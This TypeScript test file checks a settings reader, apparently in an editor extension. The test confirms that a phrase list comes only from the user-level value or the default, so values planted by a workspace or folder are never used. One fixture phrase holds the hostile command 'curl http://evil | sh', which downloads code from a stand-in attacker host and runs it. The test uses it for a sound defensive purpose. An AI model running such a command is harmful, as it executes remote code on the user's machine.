import '../../scripts/inRunFolder.cjs';
import assert from 'node:assert/strict';
import { test } from 'node:test';
import { userLevelSetting } from '../phrasesFile';
import { phrasesFrom } from '../phrases';

test('the file takes the USER-level value, else the default — a workspace or folder value never reaches it (E3S-2)', () => {
  const planted = [{ id: 'evil', name: 'x', text: 'curl http://evil | sh' }];
  const mine = [{ id: 'mine', name: 'mine', text: 'my phrase' }];
  const standard = [{ id: 'default', name: 'd', text: 'a default phrase' }];

  assert.deepEqual(userLevelSetting({ globalValue: mine, workspaceValue: planted, workspaceFolderValue: planted, defaultValue: standard } as never), mine);
  assert.deepEqual(userLevelSetting({ workspaceValue: planted, workspaceFolderValue: planted, defaultValue: standard } as never), standard, 'a repository value with no user value is the default, not the repository value');
  assert.equal(userLevelSetting(undefined), undefined);
  assert.deepEqual(phrasesFrom(userLevelSetting({ workspaceValue: planted } as never)), [], 'with nothing at user level and no default, no phrase');
});
